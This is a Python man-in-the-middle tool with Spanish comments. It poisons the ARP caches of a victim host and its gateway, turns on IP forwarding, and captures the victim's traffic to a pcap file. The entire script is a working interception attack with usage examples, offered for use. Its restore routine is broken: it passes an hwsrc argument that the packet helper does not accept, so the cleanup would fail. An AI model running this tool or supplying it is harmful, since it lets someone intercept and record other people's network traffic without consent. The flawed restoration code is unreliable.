#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ARP Spoofer Mejorado - MITM Attack Tool
Versión reconstruida con manejo adecuado de señales, 
restauración correcta y opciones avanzadas.
"""

import os
import sys
import time
import signal
import logging
import argparse
import threading
import platform
from typing import Optional
from dataclasses import dataclass

# Scapy imports específicos
try:
    from scapy.all import (
        ARP, send, getmacbyip, sniff, conf,
        Ether, IP, TCP, Raw, wrpcap
    )
    conf.verb = 0  # Silenciar Scapy por defecto
except ImportError:
    print("[!] Error: Scapy no instalado. Ejecuta: pip3 install scapy")
    sys.exit(1)


# --- Configuración de Logging ---
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(message)s',
    datefmt='%H:%M:%S'
)
logger = logging.getLogger(__name__)


@dataclass
class SpoofConfig:
    """Configuración del ataque"""
    target_ip: str
    gateway_ip: str
    interface: Optional[str] = None
    capture_file: Optional[str] = None
    filter_expr: str = "tcp port 80"
    interval: float = 2.0
    verbose: bool = False


class NetworkUtils:
    """Utilidades de red"""
    
    @staticmethod
    def check_root() -> bool:
        """Verifica privilegios de root/administrador"""
        if platform.system() == "Windows":
            import ctypes
            return ctypes.windll.shell32.IsUserAnAdmin() != 0
        return os.geteuid() == 0
    
    @staticmethod
    def validate_ip(ip: str) -> bool:
        """Valida formato de IP"""
        import ipaddress
        try:
            ipaddress.ip_address(ip)
            return True
        except ValueError:
            return False
    
    @staticmethod
    def enable_ip_forwarding(enable: bool = True) -> bool:
        """
        Habilita/deshabilita IP forwarding según el sistema operativo
        """
        system = platform.system()
        state = "1" if enable else "0"
        
        try:
            if system == "Linux":
                path = "/proc/sys/net/ipv4/ip_forward"
                with open(path, "w") as f:
                    f.write(state)
                logger.info(f"IP Forwarding {'habilitado' if enable else 'deshabilitado'} (Linux)")
                return True
                
            elif system == "Darwin":  # macOS
                # macOS usa sysctl
                import subprocess
                cmd = ["sysctl", "-w", f"net.inet.ip.forwarding={state}"]
                subprocess.run(cmd, check=True, capture_output=True)
                logger.info(f"IP Forwarding {'habilitado' if enable else 'deshabilitado'} (macOS)")
                return True
                
            elif system == "Windows":
                import subprocess
                # Windows requiere cambios en el registro + reinicio de interfaz
                logger.warning("En Windows, IP forwarding debe habilitarse manualmente o vía registro")
                return False
                
        except PermissionError:
            logger.error("Permisos insuficientes para modificar IP forwarding")
            return False
        except Exception as e:
            logger.error(f"Error modificando IP forwarding: {e}")
            return False
        
        return False
    
    @staticmethod
    def get_mac(ip: str, retry: int = 3) -> Optional[str]:
        """
        Obtiene MAC address con reintentos
        """
        for attempt in range(retry):
            mac = getmacbyip(ip)
            if mac:
                return mac
            logger.warning(f"Intento {attempt + 1}/{retry}: No se pudo obtener MAC de {ip}")
            time.sleep(1)
        return None


class ARPSpoofer:
    """Clase principal para ARP Spoofing"""
    
    def __init__(self, config: SpoofConfig):
        self.config = config
        self.target_mac: Optional[str] = None
        self.gateway_mac: Optional[str] = None
        self.running = False
        self.spoof_thread: Optional[threading.Thread] = None
        self.stop_event = threading.Event()
        self.packets_captured = []
        
    def resolve_macs(self) -> bool:
        """Resuelve las direcciones MAC necesarias"""
        logger.info("Resolviendo direcciones MAC...")
        
        self.target_mac = NetworkUtils.get_mac(self.config.target_ip)
        self.gateway_mac = NetworkUtils.get_mac(self.config.gateway_ip)
        
        if not self.target_mac:
            logger.error(f"No se pudo obtener MAC del objetivo {self.config.target_ip}")
            return False
            
        if not self.gateway_mac:
            logger.error(f"No se pudo obtener MAC del gateway {self.config.gateway_ip}")
            return False
            
        logger.info(f"Objetivo: {self.config.target_ip} -> {self.target_mac}")
        logger.info(f"Gateway: {self.config.gateway_ip} -> {self.gateway_mac}")
        return True
    
    def create_arp_packet(self, op: int, pdst: str, hwdst: str, psrc: str) -> ARP:
        """Crea paquete ARP"""
        return ARP(op=op, pdst=pdst, hwdst=hwdst, psrc=psrc)
    
    def send_spoof_packets(self):
        """Envía paquetes ARP spoofed continuamente"""
        # Paquetes para envenenar ambos lados
        # A la víctima: soy el gateway
        pkt_to_target = self.create_arp_packet(
            op=2,  # is-at (response)
            pdst=self.config.target_ip,
            hwdst=self.target_mac,
            psrc=self.config.gateway_ip
        )
        
        # Al gateway: soy la víctima
        pkt_to_gateway = self.create_arp_packet(
            op=2,
            pdst=self.config.gateway_ip,
            hwdst=self.gateway_mac,
            psrc=self.config.target_ip
        )
        
        while not self.stop_event.is_set():
            try:
                send(pkt_to_target, verbose=False, iface=self.config.interface)
                send(pkt_to_gateway, verbose=False, iface=self.config.interface)
                
                if self.config.verbose:
                    logger.debug(f"Paquetes ARP enviados (intervalo: {self.config.interval}s)")
                    
                self.stop_event.wait(self.config.interval)
                
            except Exception as e:
                logger.error(f"Error enviando ARP: {e}")
                break
    
    def restore_network(self):
        """Restaura las tablas ARP correctamente"""
        if not self.target_mac or not self.gateway_mac:
            logger.warning("No hay MACs guardadas para restaurar")
            return
            
        logger.info("Restaurando tablas ARP...")
        
        # Paquetes de restauración - enviar a las MACs correctas, NO broadcast
        # Informar al target la MAC real del gateway
        restore_target = self.create_arp_packet(
            op=2,
            pdst=self.config.target_ip,
            hwdst=self.target_mac,  # Enviar directamente al target
            psrc=self.config.gateway_ip,
            hwsrc=self.gateway_mac  # MAC real del gateway
        )
        
        # Informar al gateway la MAC real del target
        restore_gateway = self.create_arp_packet(
            op=2,
            pdst=self.config.gateway_ip,
            hwdst=self.gateway_mac,  # Enviar directamente al gateway
            psrc=self.config.target_ip,
            hwsrc=self.target_mac  # MAC real del target
        )
        
        # Enviar múltiples veces para asegurar
        try:
            for _ in range(5):
                send(restore_target, verbose=False, iface=self.config.interface)
                send(restore_gateway, verbose=False, iface=self.config.interface)
                time.sleep(0.5)
            logger.info("Restauración completada")
        except Exception as e:
            logger.error(f"Error durante restauración: {e}")
    
    def packet_handler(self, packet):
        """Callback para procesar paquetes capturados"""
        if self.config.verbose:
            if packet.haslayer(TCP):
                src = packet[IP].src if packet.haslayer(IP) else "?"
                dst = packet[IP].dst if packet.haslayer(IP) else "?"
                logger.info(f"[CAPTURADO] {src}:{packet[TCP].sport} -> {dst}:{packet[TCP].dport}")
        
        if self.config.capture_file:
            self.packets_captured.append(packet)
    
    def start_spoofing(self):
        """Inicia el thread de spoofing"""
        self.running = True
        self.spoof_thread = threading.Thread(target=self.send_spoof_packets, daemon=True)
        self.spoof_thread.start()
        logger.info("Thread de ARP spoofing iniciado")
    
    def start_sniffing(self):
        """Inicia la captura de paquetes"""
        logger.info(f"Iniciando captura con filtro: '{self.config.filter_expr}'")
        logger.info("Presiona Ctrl+C para detener...")
        
        try:
            sniff(
                filter=self.config.filter_expr,
                prn=self.packet_handler,
                store=0,
                iface=self.config.interface,
                stop_filter=lambda x: self.stop_event.is_set()
            )
        except Exception as e:
            logger.error(f"Error en sniffing: {e}")
    
    def stop(self):
        """Detiene el ataque de forma ordenada"""
        logger.info("Deteniendo ataque...")
        self.stop_event.set()
        self.running = False
        
        if self.spoof_thread and self.spoof_thread.is_alive():
            self.spoof_thread.join(timeout=5)
        
        self.restore_network()
        
        # Guardar captura si se solicitó
        if self.config.capture_file and self.packets_captured:
            try:
                wrpcap(self.config.capture_file, self.packets_captured)
                logger.info(f"Captura guardada en: {self.config.capture_file}")
            except Exception as e:
                logger.error(f"Error guardando captura: {e}")
        
        # Deshabilitar IP forwarding
        NetworkUtils.enable_ip_forwarding(False)


def signal_handler(spoofer: ARPSpoofer):
    """Manejador de señales para shutdown graceful"""
    def handler(signum, frame):
        print("\n")
        spoofer.stop()
        sys.exit(0)
    return handler


def main():
    parser = argparse.ArgumentParser(
        description="ARP Spoofer - Herramienta MITM",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Ejemplos:
  sudo %(prog)s -t 192.168.1.10 -g 192.168.1.1
  sudo %(prog)s -t 192.168.1.10 -g 192.168.1.1 -w captura.pcap
  sudo %(prog)s -t 192.168.1.10 -g 192.168.1.1 -f "tcp port 443" -v
        """
    )
    
    parser.add_argument("-t", "--target", required=True, help="IP de la víctima")
    parser.add_argument("-g", "--gateway", required=True, help="IP del gateway")
    parser.add_argument("-i", "--interface", help="Interfaz de red a usar")
    parser.add_argument("-w", "--write", help="Archivo para guardar captura (.pcap)")
    parser.add_argument("-f", "--filter", default="tcp port 80", help="Filtro BPF (default: 'tcp port 80')")
    parser.add_argument("--interval", type=float, default=2.0, help="Intervalo entre paquetes ARP (segundos)")
    parser.add_argument("-v", "--verbose", action="store_true", help="Modo verbose")
    
    args = parser.parse_args()
    
    # Validaciones
    if not NetworkUtils.check_root():
        logger.error("Este script requiere privilegios de root/administrador")
        sys.exit(1)
    
    if not NetworkUtils.validate_ip(args.target):
        logger.error(f"IP objetivo inválida: {args.target}")
        sys.exit(1)
        
    if not NetworkUtils.validate_ip(args.gateway):
        logger.error(f"IP gateway inválida: {args.gateway}")
        sys.exit(1)
    
    # Configuración
    config = SpoofConfig(
        target_ip=args.target,
        gateway_ip=args.gateway,
        interface=args.interface,
        capture_file=args.write,
        filter_expr=args.filter,
        interval=args.interval,
        verbose=args.verbose
    )
    
    # Crear spoofer
    spoofer = ARPSpoofer(config)
    
    # Registrar manejadores de señal
    signal.signal(signal.SIGINT, signal_handler(spoofer))
    signal.signal(signal.SIGTERM, signal_handler(spoofer))
    
    # Habilitar IP forwarding
    if not NetworkUtils.enable_ip_forwarding(True):
        logger.error("No se pudo habilitar IP forwarding")
        sys.exit(1)
    
    # Resolver MACs
    if not spoofer.resolve_macs():
        sys.exit(1)
    
    # Iniciar ataque
    spoofer.start_spoofing()
    
    # Iniciar sniffing (bloqueante)
    spoofer.start_sniffing()
    
    # Limpieza al salir
    spoofer.stop()


if __name__ == "__main__":
    main()
